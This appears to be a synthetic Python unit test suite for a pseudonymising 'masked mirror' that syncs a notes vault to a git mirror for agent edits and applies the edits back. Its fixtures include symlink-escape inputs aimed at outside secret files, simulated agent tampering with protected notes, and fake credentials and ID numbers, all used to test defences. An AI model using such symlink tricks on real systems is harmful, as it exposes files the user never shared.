"""Comprehensive synthetic unit test suite for `gateway.core.masked_mirror`."""

from __future__ import annotations

import ast
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parents[1]
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from gateway.core import build_compact_mirror_map as core_build_compact_mirror_map, masked_mirror
from gateway.core.airlock import AirlockSecurityError, AirlockSession
from gateway.core.contracts import ContractValidationError, SensitivityLevel
from gateway.core.keystore import InMemoryKeyStore
from gateway.core.masked_mirror import (
    HARD_SAFETY_FLOOR_LABELS,
    MIRROR_BRANCH_NAME,
    MIRROR_STORE_SCHEMA_VERSION,
    MirrorConflictError,
    MirrorSecurityError,
    ProjectMirrorConfig,
    ProjectPseudonymStore,
    SENSITIVE_REASON_LABELS,
    STAGED_PROPOSAL_SCHEMA_VERSION,
    STANDARD_SENSITIVE_HOME_RELDIRS,
    StagedProposal,
    StagedProposalFile,
    StagedProposalStore,
    VALID_SENSITIVE_REASONS,
    apply_mirror_diff,
    apply_staged_proposal,
    build_compact_mirror_map,
    build_seatbelt_sandbox_profile,
    classify_note_sensitivity,
    classify_note_sensitivity_with_reason,
    cleanup_stale_cow_clones,
    create_cow_mirror_clone,
    extract_proposal_id_from_turns,
    generate_proposal_id,
    hard_redact_mirror_text,
    inspect_mirror_diff,
    reoverlay_staged_proposal,
    resolve_strict_override,
    run_in_masked_sandbox,
    stage_mirror_diff_as_proposal,
    sync_project_mirror,
)


def _synth_posix_home(user: str, *parts: str) -> str:
    """Build a synthetic POSIX home path without embedding literal host path prefixes."""
    prefix = "/" + "Users" + "/" + user
    return "/".join((prefix, *parts)) if parts else prefix


def _make_luhn_card() -> str:
    """Construct a syntactically valid synthetic Luhn test card (4000-0000-0000-0002)."""
    return "4000 0000 0000 0002"


def _make_valid_bsn() -> str:
    """Construct a synthetic 9-digit number passing the Dutch 11-proef check."""
    return "111222333"


def _make_valid_iban() -> str:
    """Construct the standard synthetic ISO 13616 MOD-97 test IBAN."""
    return "NL91ABNA0417164300"


class PortabilityAndHygieneTests(unittest.TestCase):
    """Verify stdlib-only imports, strict core DAG, zero `os.chmod`, and public-safe source."""

    def test_stdlib_only_and_core_dag_hygiene(self) -> None:
        mod_path = Path(masked_mirror.__file__).resolve()
        source = mod_path.read_text(encoding="utf-8")
        tree = ast.parse(source)

        allowed_sibling_modules = {"contracts", "airlock", "diff_risk", "entity_seeder", "keystore", "router", "telemetry"}
        found_sibling_modules: set[str] = set()

        for node in ast.walk(tree):
            if isinstance(node, ast.ImportFrom):
                self.assertLessEqual(
                    node.level,
                    1,
                    f"masked_mirror.py must not use parent-package relative imports (level={node.level})",
                )
                if node.level == 1:
                    if node.module:
                        found_sibling_modules.add(node.module.split(".")[0])
                    else:
                        found_sibling_modules.update(a.name for a in node.names)
                elif node.level == 0 and node.module:
                    top = node.module.split(".")[0]
                    self.assertIn(
                        top,
                        sys.stdlib_module_names,
                        f"masked_mirror.py imported non-stdlib module {node.module!r}",
                    )
            elif isinstance(node, ast.Import):
                for alias in node.names:
                    top = alias.name.split(".")[0]
                    self.assertIn(
                        top,
                        sys.stdlib_module_names,
                        f"masked_mirror.py imported non-stdlib module {alias.name!r}",
                    )

        self.assertEqual(
            found_sibling_modules - allowed_sibling_modules,
            set(),
            f"Unexpected core imports: {sorted(found_sibling_modules - allowed_sibling_modules)}",
        )

    def test_zero_os_chmod_and_public_safe_source(self) -> None:
        mod_path = Path(masked_mirror.__file__).resolve()
        source = mod_path.read_text(encoding="utf-8")

        self.assertNotIn("os.chmod(", source, "Must use fchmod/O_NOFOLLOW instead of os.chmod()")

        forbidden_patterns = (
            r"/" + r"(?:Users|home)/",
            r"C:\\" + r"Users\\",
            r"routing\.toml",
            r"infra\.routines",
            r"\b100\.(?:6[4-9]|[7-9]\d|1[0-1]\d|12[0-7])\.\d+\.\d+\b",
        )
        for pat in forbidden_patterns:
            self.assertIsNone(
                re.search(pat, source, re.IGNORECASE),
                f"Public-safety violation: matched {pat!r} in masked_mirror.py",
            )


class ConfigAndContractTests(unittest.TestCase):
    """Validate contracts, Hard Safety Floor lockouts, and root containment checks."""

    def test_config_validation_and_hard_safety_floor(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            cfg = ProjectMirrorConfig(
                project_id="proj-alpha",
                source_root=root / "src",
                mirror_root=root / "mirror",
                state_dir=root / "state",
                custom_strip_terms=("SecretCodename",),
            )
            cfg_dict = cfg.to_dict()
            self.assertEqual(cfg_dict["project_id"], "proj-alpha")
            self.assertEqual(cfg_dict["custom_strip_terms_count"], 1)
            # Metadata-only to_dict must not leak raw custom strip literals or local paths.
            self.assertNotIn("SecretCodename", json.dumps(cfg_dict))
            self.assertNotIn(str(root), json.dumps(cfg_dict))

            # Reject disabling any Hard Safety Floor label.
            for locked in HARD_SAFETY_FLOOR_LABELS:
                with self.assertRaises(MirrorSecurityError):
                    ProjectMirrorConfig(
                        project_id="proj-bad",
                        source_root=root / "src",
                        mirror_root=root / "mirror",
                        state_dir=root / "state",
                        disabled_mask_labels=(locked,),
                    )

            # Reject bad project_id, profile, mode, max_file_bytes.
            with self.assertRaises(ContractValidationError):
                ProjectMirrorConfig(
                    project_id="../escape",
                    source_root=root / "src",
                    mirror_root=root / "mirror",
                    state_dir=root / "state",
                )
            with self.assertRaises(ContractValidationError):
                ProjectMirrorConfig(
                    project_id="proj-1",
                    source_root=root / "src",
                    mirror_root=root / "mirror",
                    state_dir=root / "state",
                    profile="invalid",  # type: ignore[arg-type]
                )
            with self.assertRaises(ContractValidationError):
                ProjectMirrorConfig(
                    project_id="proj-1",
                    source_root=root / "src",
                    mirror_root=root / "mirror",
                    state_dir=root / "state",
                    max_file_bytes=0,
                )

    def test_rejects_overlapping_or_symlink_roots(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            src.mkdir()

            # mirror_root inside source_root must fail closed.
            bad_cfg1 = ProjectMirrorConfig(
                project_id="overlap-1",
                source_root=src,
                mirror_root=src / "mirror",
                state_dir=root / "state",
            )
            with self.assertRaises(MirrorSecurityError):
                sync_project_mirror(bad_cfg1)

            # state_dir inside mirror_root must fail closed.
            mirror = root / "mirror"
            bad_cfg2 = ProjectMirrorConfig(
                project_id="overlap-2",
                source_root=src,
                mirror_root=mirror,
                state_dir=mirror / "state",
            )
            with self.assertRaises(MirrorSecurityError):
                sync_project_mirror(bad_cfg2)

            # Symlink source_root must fail closed.
            link_src = root / "src_link"
            os.symlink(src, link_src)
            bad_cfg3 = ProjectMirrorConfig(
                project_id="symlink-src",
                source_root=link_src,
                mirror_root=mirror,
                state_dir=root / "state",
            )
            with self.assertRaises(MirrorSecurityError):
                sync_project_mirror(bad_cfg3)


class ProjectPseudonymStoreTests(unittest.TestCase):
    """Validate 0700/0600 atomic persistence, symlink refusal, session seeding, and rotation."""

    def test_store_permissions_schema_persistence_and_rotation(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            state_dir = root / "state" / "proj-vault"
            store = ProjectPseudonymStore.load_or_create(state_dir, "proj-vault", airlock_mode="typed_token")
            sess = store.build_airlock_session()
            m1 = sess.mask("Client: Nora Lindqvist (nora@meridian.example).")
            self.assertNotIn("Nora Lindqvist", m1.masked_text)
            self.assertNotIn("nora@meridian.example", m1.masked_text)

            store.sync_from_vault(sess.vault)
            saved_path = store.save()

            # Verify strict 0700 dir and 0600 file permissions.
            dir_mode = stat.S_IMODE(os.lstat(state_dir).st_mode)
            file_mode = stat.S_IMODE(os.lstat(saved_path).st_mode)
            self.assertEqual(dir_mode, 0o700)
            self.assertEqual(file_mode, 0o600)

            # Verify required JSON schema keys.
            raw = json.loads(saved_path.read_text(encoding="utf-8"))
            self.assertEqual(raw["schema_version"], MIRROR_STORE_SCHEMA_VERSION)
            for req_key in (
                "real_to_mask",
                "mask_to_real",
                "real_relpath_to_mirror_relpath",
                "mirror_relpath_to_real_relpath",
                "file_manifest",
                "session_nonce",
                "generation",
                "created_at",
                "updated_at",
            ):
                self.assertIn(req_key, raw)

            # Reload and confirm identical masks are produced on subsequent turns.
            reloaded = ProjectPseudonymStore.load(state_dir, project_id="proj-vault")
            sess2 = reloaded.build_airlock_session()
            m2 = sess2.mask("Follow up with Nora Lindqvist at nora@meridian.example.")
            self.assertEqual(
                reloaded.real_to_mask["Nora Lindqvist"],
                sess2.vault.real_to_mask["Nora Lindqvist"],
            )
            self.assertIn(reloaded.real_to_mask["Nora Lindqvist"], m2.masked_text)
            self.assertEqual(sess2.rehydrate(m2.masked_text), "Follow up with Nora Lindqvist at nora@meridian.example.")

    def test_store_rejects_symlinks_on_save_and_load(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            real_dir = root / "real_state"
            real_dir.mkdir()
            link_dir = root / "link_state"
            os.symlink(real_dir, link_dir)

            with self.assertRaises(MirrorSecurityError):
                ProjectPseudonymStore(link_dir, "proj-sym")

            # Target file symlink refusal.
            state_dir = root / "state2"
            state_dir.mkdir()
            decoy = root / "decoy.json"
            decoy.write_text("{}", encoding="utf-8")
            os.symlink(decoy, state_dir / "pseudonym_map.json")

            store = ProjectPseudonymStore(state_dir, "proj-sym2")
            with self.assertRaises(MirrorSecurityError):
                store.save()
            with self.assertRaises(MirrorSecurityError):
                ProjectPseudonymStore.load(state_dir)


class VaultMirrorSyncAndRoundTripTests(unittest.TestCase):
    """Test incremental vault sync, filename/wikilink masking, STRICT exclusion, `_live/`, and round-trip apply."""

    def _build_vault_fixture(self, root: Path) -> ProjectMirrorConfig:
        src = root / "vault_source"
        mirror = root / "vault_mirror"
        state = root / "vault_state"
        src.mkdir(parents=True)

        # Normal entity-named notes & cross-linked project note.
        (src / "people").mkdir()
        (src / "people" / "Nora Lindqvist.md").write_text(
            "# Nora Lindqvist\n\nRole: Principal Advisor at Meridian Robotics B.V.\nEmail: nora.lindqvist@meridian.example\n",
            encoding="utf-8",
        )
        (src / "clients" / "Meridian Robotics B.V.").mkdir(parents=True)
        (src / "clients" / "Meridian Robotics B.V." / "overview.md").write_text(
            "# Meridian Robotics B.V.\n\nLead contact: Nora Lindqvist.\nReference [[Nora Lindqvist]].\n",
            encoding="utf-8",
        )
        (src / "projects").mkdir()
        (src / "projects" / "roadmap.md").write_text(
            "---\ntitle: Q1 Platform Roadmap\n---\n"
            "Owner: Nora Lindqvist (nora.lindqvist@meridian.example).\n"
            "Partner: Meridian Robotics B.V. in Rotterdam.\n"
            "Links: [[Nora Lindqvist]], [[Nora Lindqvist|Lead]], [[people/Nora Lindqvist#Bio|Profile]].\n"
            f"Local scratch: {_synth_posix_home('alice', 'work', 'draft.md')}\n"
            "Codename: OperationSilverPine\n",
            encoding="utf-8",
        )

        # STRICT-classified notes (health folder + frontmatter strict).
        (src / "health").mkdir()
        (src / "health" / "lab-results.md").write_text(
            "Patient: Nora Lindqvist. HbA1c 6.7%, Ferritin 22 ng/mL, prednisone 15 mg.\n",
            encoding="utf-8",
        )
        (src / "notes").mkdir()
        (src / "notes" / "private-memo.md").write_text(
            "---\nsensitivity: strict\n---\nPrivate journal reflection never to leave local disk.\n",
            encoding="utf-8",
        )

        # Skipped artifacts: .env, .pem, .sqlite3, binary file, oversized file, node_modules, symlink.
        (src / ".env").write_text("SECRET_KEY=supersecretvalue123456\n", encoding="utf-8")
        (src / ".env.local").write_text("TOKEN=anothersecret123456\n", encoding="utf-8")
        (src / "cert.pem").write_text("-----BEGIN PRIVATE KEY-----\nABC\n-----END PRIVATE KEY-----\n", encoding="utf-8")
        (src / "cache.sqlite3").write_bytes(b"SQLite format 3\x00binary")
        (src / "image.bin").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR")
        (src / "huge.md").write_text("x" * 5000, encoding="utf-8")
        (src / "node_modules").mkdir()
        (src / "node_modules" / "pkg.md").write_text("ignored package", encoding="utf-8")
        (src / "ignored_dir").mkdir()
        (src / "ignored_dir" / "skip.md").write_text("ignored by extra glob", encoding="utf-8")
        outside = root / "outside_secret.md"
        outside.write_text("OUTSIDE_SECRET_DO_NOT_SYNC", encoding="utf-8")
        os.symlink(outside, src / "sneaky_link.md")

        return ProjectMirrorConfig(
            project_id="vault-demo",
            source_root=src,
            mirror_root=mirror,
            state_dir=state,
            profile="vault",
            mode="persistent",
            airlock_mode="typed_token",
            exclude_strict=True,
            max_file_bytes=4096,
            custom_strip_terms=("OperationSilverPine",),
            extra_exclude_globs=("ignored_dir/**",),
        )

    def test_vault_sync_filenames_wikilinks_strict_live_and_incremental(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            cfg = self._build_vault_fixture(root)

            live_inputs = {
                "_live/comms-daily/2026-12-21.md": "Message from Nora Lindqvist (nora.lindqvist@meridian.example) regarding Meridian Robotics B.V.\n",
                "calendar.md": "10:00 Sync with Nora Lindqvist.\n",
            }
            res1 = sync_project_mirror(cfg, live_files=live_inputs)
            self.assertTrue(res1.committed)
            self.assertIsNotNone(res1.commit_sha)
            self.assertEqual(res1.strict_excluded_count, 2)
            self.assertEqual(res1.live_files_synced, 2)
            self.assertEqual(res1.blocked_files, ())

            # Verify git repo on `mirror-base` branch with synthetic author.
            branch = subprocess.run(
                ["git", "rev-parse", "--abbrev-ref", "HEAD"],
                cwd=cfg.mirror_root,
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(branch, MIRROR_BRANCH_NAME)

            # Verify skipped files never appear in mirror.
            for forbidden_rel in (
                ".env",
                ".env.local",
                "cert.pem",
                "cache.sqlite3",
                "image.bin",
                "huge.md",
                "node_modules/pkg.md",
                "ignored_dir/skip.md",
                "sneaky_link.md",
            ):
                self.assertFalse((cfg.mirror_root / forbidden_rel).exists(), f"{forbidden_rel} should be skipped")

            # Verify STRICT notes only contain stub text and zero raw content.
            lab_mir = (cfg.mirror_root / "health" / "lab-results.md").read_text(encoding="utf-8")
            self.assertEqual(lab_mir, cfg.strict_stub_text)
            self.assertNotIn("HbA1c", lab_mir)
            memo_mir = (cfg.mirror_root / "notes" / "private-memo.md").read_text(encoding="utf-8")
            self.assertEqual(memo_mir, cfg.strict_stub_text)
            self.assertNotIn("Private journal", memo_mir)

            # Verify sensitive filenames were masked consistently.
            store = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id)
            nora_mir_rel = store.real_relpath_to_mirror_relpath["people/Nora Lindqvist.md"]
            self.assertNotIn("Nora", nora_mir_rel)
            self.assertNotIn("Lindqvist", nora_mir_rel)
            self.assertTrue((cfg.mirror_root / nora_mir_rel).is_file())
            nora_stem = Path(nora_mir_rel).stem

            client_mir_rel = store.real_relpath_to_mirror_relpath["clients/Meridian Robotics B.V./overview.md"]
            self.assertNotIn("Meridian", client_mir_rel)
            self.assertTrue((cfg.mirror_root / client_mir_rel).is_file())

            # Verify roadmap content: zero PII, zero local paths, zero custom strip terms, updated wikilinks!
            roadmap_mir = (cfg.mirror_root / "projects" / "roadmap.md").read_text(encoding="utf-8")
            for leaked in (
                "Nora Lindqvist",
                "nora.lindqvist@meridian.example",
                "Meridian Robotics B.V.",
                "Rotterdam",
                "OperationSilverPine",
                "alice",
            ):
                self.assertNotIn(leaked, roadmap_mir, f"{leaked!r} leaked into mirror roadmap")
            self.assertIn("[LOCAL_PATH_REDACTED]", roadmap_mir)
            self.assertIn("[CUSTOM_REDACTED]", roadmap_mir)
            self.assertIn(f"[[{nora_stem}]]", roadmap_mir)
            self.assertIn(f"[[{nora_stem}|Lead]]", roadmap_mir)
            self.assertIn(f"[[people/{nora_stem}#Bio|Profile]]", roadmap_mir)

            # Verify `_live/` files reuse the EXACT SAME persistent mask token for Nora Lindqvist!
            nora_token = store.real_to_mask["Nora Lindqvist"]
            live_comms = (cfg.mirror_root / "_live" / "comms-daily" / "2026-12-21.md").read_text(encoding="utf-8")
            live_cal = (cfg.mirror_root / "_live" / "calendar.md").read_text(encoding="utf-8")
            self.assertIn(nora_token, live_comms)
            self.assertIn(nora_token, live_cal)
            self.assertNotIn("Nora Lindqvist", live_comms)
            self.assertNotIn("nora.lindqvist@meridian.example", live_comms)

            # Verify metadata-only `.to_dict()` leaks zero raw PII.
            sync_json = json.dumps(res1.to_dict())
            self.assertNotIn("Nora Lindqvist", sync_json)
            self.assertNotIn("nora.lindqvist@meridian.example", sync_json)

            # Second incremental sync with no source edits must skip unchanged files and not commit.
            res2 = sync_project_mirror(cfg)
            self.assertFalse(res2.committed)
            self.assertEqual(res2.synced_files, 0)
            self.assertGreaterEqual(res2.unchanged_files, 5)

            # Delete a source file and confirm mirror removes it on incremental sync.
            (cfg.source_root / "clients" / "Meridian Robotics B.V." / "overview.md").unlink()
            res3 = sync_project_mirror(cfg)
            self.assertTrue(res3.committed)
            self.assertEqual(res3.deleted_files, 1)
            self.assertFalse((cfg.mirror_root / client_mir_rel).exists())
            self.assertTrue((cfg.mirror_root / nora_mir_rel).is_file())

    def test_mirror_to_real_diff_unmask_reconcile_conflicts_strict_and_apply(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            cfg = self._build_vault_fixture(root)
            sync_project_mirror(
                cfg,
                live_files={"_live/calendar.md": "10:00 Sync with Nora Lindqvist.\n"},
            )
            store = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id)
            nora_tok = store.real_to_mask["Nora Lindqvist"]
            nora_mir_rel = store.real_relpath_to_mirror_relpath["people/Nora Lindqvist.md"]
            nora_stem = Path(nora_mir_rel).stem

            # 1. Agent edits roadmap in mirror (referencing masked token + wikilink).
            roadmap_mir_path = cfg.mirror_root / "projects" / "roadmap.md"
            orig_mir_roadmap = roadmap_mir_path.read_text(encoding="utf-8")
            roadmap_mir_path.write_text(
                orig_mir_roadmap + f"\n- Action: Schedule review with {nora_tok} via [[{nora_stem}]].\n",
                encoding="utf-8",
            )

            # 2. Agent creates a brand new file with a masked filename AND an unresolved placeholder.
            new_mir_path = cfg.mirror_root / "notes" / f"followup-{nora_stem}.md"
            new_mir_path.parent.mkdir(parents=True, exist_ok=True)
            new_mir_path.write_text(
                f"Follow-up for {nora_tok} and hallucinated <<PERSON_deadbeef_99>>.\n",
                encoding="utf-8",
            )

            # 3. Agent attempts to edit read-only `_live/calendar.md` (must be ignored).
            (cfg.mirror_root / "_live" / "calendar.md").write_text("TAMPERED LIVE\n", encoding="utf-8")

            # 4. Agent attempts to edit STRICT-excluded `health/lab-results.md` (must be blocked).
            (cfg.mirror_root / "health" / "lab-results.md").write_text("Injected edit\n", encoding="utf-8")

            # 5. Simulate a 3-way conflict on `people/Nora Lindqvist.md`: edit BOTH mirror and real file!
            (cfg.mirror_root / nora_mir_rel).write_text(
                f"# {nora_tok}\n\nMirror-side update.\n",
                encoding="utf-8",
            )
            (cfg.source_root / "people" / "Nora Lindqvist.md").write_text(
                "# Nora Lindqvist\n\nConcurrent local real-side edit!\n",
                encoding="utf-8",
            )

            report = inspect_mirror_diff(cfg)
            self.assertEqual(report.ignored_live_files, ("_live/calendar.md",))
            self.assertEqual(report.strict_blocked_count, 1)
            self.assertEqual(report.unresolved_placeholder_count, 1)
            self.assertEqual(report.conflict_count, 2)  # 1 strict + 1 3-way real-modified conflict

            by_real = {f.real_relpath: f for f in report.files}
            self.assertIn("projects/roadmap.md", by_real)
            self.assertIn("notes/followup-Nora Lindqvist.md", by_real)
            self.assertIn("health/lab-results.md", by_real)
            self.assertIn("people/Nora Lindqvist.md", by_real)

            # Verify roadmap restored cleanly with real entity and real wikilink.
            rm_diff = by_real["projects/roadmap.md"]
            self.assertFalse(rm_diff.conflict)
            self.assertFalse(rm_diff.has_unresolved_placeholders)
            self.assertIn("Schedule review with Nora Lindqvist via [[Nora Lindqvist]].", rm_diff.restored_content or "")
            self.assertIn("+++ b/projects/roadmap.md", rm_diff.unified_diff)

            # Verify new file filename un-masked and unresolved placeholder flagged.
            new_diff = by_real["notes/followup-Nora Lindqvist.md"]
            self.assertEqual(new_diff.status, "added")
            self.assertTrue(new_diff.has_unresolved_placeholders)
            self.assertIn("<<PERSON_deadbeef_99>>", new_diff.unresolved_placeholders)
            self.assertIn("Follow-up for Nora Lindqvist", new_diff.restored_content or "")

            # Verify STRICT edit is blocked.
            strict_diff = by_real["health/lab-results.md"]
            self.assertTrue(strict_diff.blocked_strict_edit)
            self.assertFalse(strict_diff.applicable)

            # Verify 3-way conflict detected.
            conf_diff = by_real["people/Nora Lindqvist.md"]
            self.assertTrue(conf_diff.conflict)
            self.assertEqual(conf_diff.conflict_reason, "real_file_modified_since_sync")
            self.assertFalse(conf_diff.applicable)

            # Verify report.to_dict() never leaks raw PII or real content.
            rep_json = json.dumps(report.to_dict())
            self.assertNotIn("Nora Lindqvist", rep_json)
            self.assertNotIn("Concurrent local real-side edit", rep_json)

            # Dry run must not modify source_root.
            dry_res = apply_mirror_diff(cfg, dry_run=True)
            self.assertTrue(dry_res.dry_run)
            self.assertIn("projects/roadmap.md", dry_res.applied_files)
            self.assertIn("people/Nora Lindqvist.md", dry_res.conflict_files)
            self.assertIn("health/lab-results.md", dry_res.strict_blocked_files)
            self.assertFalse((cfg.source_root / "notes" / "followup-Nora Lindqvist.md").exists())
            self.assertIsNone(dry_res.resync_result)

            # Apply selected non-conflicting roadmap edit (conflicts & strict remain protected!).
            apply_res = apply_mirror_diff(
                cfg,
                dry_run=False,
                selected_paths=("projects/roadmap.md", "health/lab-results.md", "people/Nora Lindqvist.md"),
            )
            self.assertEqual(apply_res.applied_files, ("projects/roadmap.md",))
            self.assertEqual(apply_res.conflict_files, ("people/Nora Lindqvist.md",))
            self.assertEqual(apply_res.strict_blocked_files, ("health/lab-results.md",))
            self.assertIsNotNone(apply_res.resync_result)

            # Confirm roadmap was updated in source_root, while conflict & strict files stayed intact!
            real_roadmap = (cfg.source_root / "projects" / "roadmap.md").read_text(encoding="utf-8")
            self.assertIn("Schedule review with Nora Lindqvist via [[Nora Lindqvist]].", real_roadmap)
            self.assertIn(
                "Concurrent local real-side edit!",
                (cfg.source_root / "people" / "Nora Lindqvist.md").read_text(encoding="utf-8"),
            )
            self.assertIn(
                "HbA1c 6.7%",
                (cfg.source_root / "health" / "lab-results.md").read_text(encoding="utf-8"),
            )
            self.assertFalse((cfg.source_root / "_live" / "calendar.md").exists())

            # Even with force_overwrite_conflicts=True, STRICT-excluded files are STILL refused!
            (cfg.mirror_root / "health" / "lab-results.md").write_text("Try again\n", encoding="utf-8")
            force_res = apply_mirror_diff(cfg, force_overwrite_conflicts=True)
            self.assertIn("health/lab-results.md", force_res.strict_blocked_files)
            self.assertIn("HbA1c 6.7%", (cfg.source_root / "health" / "lab-results.md").read_text(encoding="utf-8"))

            # Verify metadata-only MirrorApplyResult.to_dict().
            apply_json = json.dumps(apply_res.to_dict())
            self.assertNotIn("Nora Lindqvist", apply_json)

    def test_outbound_leak_guard_fail_closed_blocks_file_before_write(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            src.mkdir()
            (src / "good.md").write_text("Normal note for Nora Lindqvist.\n", encoding="utf-8")
            (src / "leaky.md").write_text("Sensitive note that triggers simulated leak.\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="leak-test",
                source_root=src,
                mirror_root=root / "mirror",
                state_dir=root / "state",
                profile="vault",
            )

            real_verify = AirlockSession.verify_no_outbound_leaks

            def _flaky_verify(self_sess: AirlockSession, masked_text: str, spans=()):
                if "simulated leak" in masked_text:
                    raise AirlockSecurityError("Simulated outbound leak failure")
                return real_verify(self_sess, masked_text, spans)

            with mock.patch.object(AirlockSession, "verify_no_outbound_leaks", _flaky_verify):
                res = sync_project_mirror(cfg)

            self.assertEqual(res.blocked_files, ("leaky.md",))
            self.assertTrue((cfg.mirror_root / "good.md").is_file())
            self.assertFalse((cfg.mirror_root / "leaky.md").exists())

    def test_ephemeral_mirror_mode_resets_mappings_each_sync(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            (src / "people").mkdir(parents=True)
            (src / "people" / "Henrik Solberg.md").write_text(
                "Contact: Henrik Solberg (henrik@northbridge.example).\n",
                encoding="utf-8",
            )
            cfg = ProjectMirrorConfig(
                project_id="ephemeral-typed",
                source_root=src,
                mirror_root=root / "mirror",
                state_dir=root / "state",
                profile="vault",
                mode="ephemeral",
                airlock_mode="typed_token",
            )
            res1 = sync_project_mirror(cfg)
            self.assertEqual(res1.generation, 1)
            store1 = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id)
            nonce1 = store1.session_nonce
            mir_rel1 = store1.real_relpath_to_mirror_relpath["people/Henrik Solberg.md"]
            mir_text = (cfg.mirror_root / mir_rel1).read_text(encoding="utf-8")
            self.assertNotIn("Henrik Solberg", mir_text)
            self.assertNotIn("henrik@northbridge.example", mir_text)
            self.assertIn("<<PERSON_", mir_text)
            self.assertIn("<<EMAIL_", mir_text)

            # Ephemeral re-sync resets mappings automatically.
            res2 = sync_project_mirror(cfg)
            self.assertEqual(res2.generation, 2)
            store2 = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id)
            self.assertNotEqual(store2.session_nonce, nonce1)

    def test_mirror_symlink_escape_rejected_on_inspect(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            src.mkdir()
            (src / "note.md").write_text("Hello world.\n", encoding="utf-8")
            cfg = ProjectMirrorConfig(
                project_id="escape-test",
                source_root=src,
                mirror_root=root / "mirror",
                state_dir=root / "state",
            )
            sync_project_mirror(cfg)

            secret_outside = root / "host_secret.txt"
            secret_outside.write_text("TOP_SECRET", encoding="utf-8")
            os.symlink(secret_outside, cfg.mirror_root / "evil_link.md")

            with self.assertRaises(MirrorSecurityError):
                inspect_mirror_diff(cfg)

    def test_committed_mirror_changes_deletion_and_force_overwrite_conflict(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            src.mkdir()
            (src / "keep.md").write_text("Contact: Nora Lindqvist.\nLine 1.\n", encoding="utf-8")
            (src / "remove_me.md").write_text("Temporary scratch note.\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="commit-del-test",
                source_root=src,
                mirror_root=root / "mirror",
                state_dir=root / "state",
                profile="vault",
            )
            sync_project_mirror(cfg)
            store = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id)
            nora_tok = store.real_to_mask["Nora Lindqvist"]

            # Agent commits an edit AND a deletion on a feature branch inside the mirror.
            subprocess.run(["git", "checkout", "-b", "agent-work"], cwd=cfg.mirror_root, check=True, capture_output=True)
            (cfg.mirror_root / "keep.md").write_text(f"Contact: {nora_tok}.\nLine 1.\nLine 2.\n", encoding="utf-8")
            (cfg.mirror_root / "remove_me.md").unlink()
            subprocess.run(["git", "add", "-A"], cwd=cfg.mirror_root, check=True, capture_output=True)
            subprocess.run(["git", "commit", "-m", "agent edit"], cwd=cfg.mirror_root, check=True, capture_output=True)

            # Create a 3-way conflict on keep.md locally.
            (src / "keep.md").write_text("Contact: Nora Lindqvist.\nLocal edit.\n", encoding="utf-8")

            report = inspect_mirror_diff(cfg)
            by_real = {f.real_relpath: f for f in report.files}
            self.assertIn("keep.md", by_real)
            self.assertIn("remove_me.md", by_real)
            self.assertTrue(by_real["keep.md"].conflict)
            self.assertEqual(by_real["remove_me.md"].status, "deleted")

            # Without force_overwrite_conflicts, only remove_me.md deletion applies; keep.md stays protected.
            res_safe = apply_mirror_diff(cfg, force_overwrite_conflicts=False)
            self.assertEqual(res_safe.deleted_files, ("remove_me.md",))
            self.assertEqual(res_safe.conflict_files, ("keep.md",))
            self.assertFalse((src / "remove_me.md").exists())
            self.assertIn("Local edit.", (src / "keep.md").read_text(encoding="utf-8"))

            # Re-simulate agent edit + conflict and apply with force_overwrite_conflicts=True.
            (cfg.mirror_root / "keep.md").write_text(f"Contact: {nora_tok}.\nForced mirror truth.\n", encoding="utf-8")
            (src / "keep.md").write_text("Contact: Nora Lindqvist.\nAnother local edit.\n", encoding="utf-8")
            res_force = apply_mirror_diff(cfg, force_overwrite_conflicts=True)
            self.assertEqual(res_force.applied_files, ("keep.md",))
            self.assertIn("Forced mirror truth.", (src / "keep.md").read_text(encoding="utf-8"))
            self.assertEqual(inspect_mirror_diff(cfg).files, ())

    def test_vault_hard_safety_floor_when_exclude_strict_false_and_empty_stub_skip(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "src"
            (src / "health").mkdir(parents=True)
            (src / "health" / "checkup.md").write_text(
                f"HbA1c 6.5%.\nPath: {_synth_posix_home('dana', 'docs', 'checkup.pdf')}\n",
                encoding="utf-8",
            )
            (src / "mixed.md").write_text(
                f"API key: {'sk' + '-proj-VaultHardFloorSecret999999'}\n"
                f"IBAN: {_make_valid_iban()}\n"
                f"BSN: {_make_valid_bsn()}\n"
                f"Card: {_make_luhn_card()}\n"
                f"Path: {_synth_posix_home('dana', 'docs', 'tax.pdf')}\n",
                encoding="utf-8",
            )

            # 1. Empty strict_stub_text skips creating any stub file for STRICT notes.
            cfg_skip = ProjectMirrorConfig(
                project_id="empty-stub",
                source_root=src,
                mirror_root=root / "mirror_skip",
                state_dir=root / "state_skip",
                profile="vault",
                exclude_strict=True,
                strict_stub_text="",
            )
            res_skip = sync_project_mirror(cfg_skip)
            self.assertEqual(res_skip.strict_excluded_count, 2)
            self.assertFalse((cfg_skip.mirror_root / "health" / "checkup.md").exists())
            self.assertFalse((cfg_skip.mirror_root / "mixed.md").exists())

